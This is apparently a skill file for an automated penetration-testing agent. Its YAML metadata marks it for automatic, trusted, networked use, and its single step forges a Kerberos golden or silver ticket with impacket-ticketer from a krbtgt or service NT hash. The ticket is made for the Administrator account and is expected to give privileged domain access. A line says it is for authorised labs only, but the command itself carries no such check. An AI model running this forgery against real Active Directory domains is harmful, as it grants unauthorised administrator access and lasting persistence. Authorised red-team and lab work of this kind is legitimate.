---
id: gap-active-directory-golden-silver
name: Golden and Silver tickets
description: Forge Kerberos tickets from krbtgt/service hashes and test access.
category: active-directory
triggers: [golden ticket, silver ticket, krbtgt, kerberos forge]
tools: [impacket-ticketer, impacket-psexec]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 81
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Golden / Silver ticket

Authorized lab only. Requires `AD_DOMAIN`, `AD_DOMAIN_SID`, and a hash.

## Steps

### 1. Forge a ticket

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_DOMAIN_SID:?set AD_DOMAIN_SID}" "${AD_HASH:?set AD_HASH}"
impacket-ticketer -nthash "$AD_HASH" -domain-sid "$AD_DOMAIN_SID" -domain "$AD_DOMAIN" Administrator 2>&1 | tail -20
```

## Expected

A ccache/kirbi accepted by the domain for privileged access.
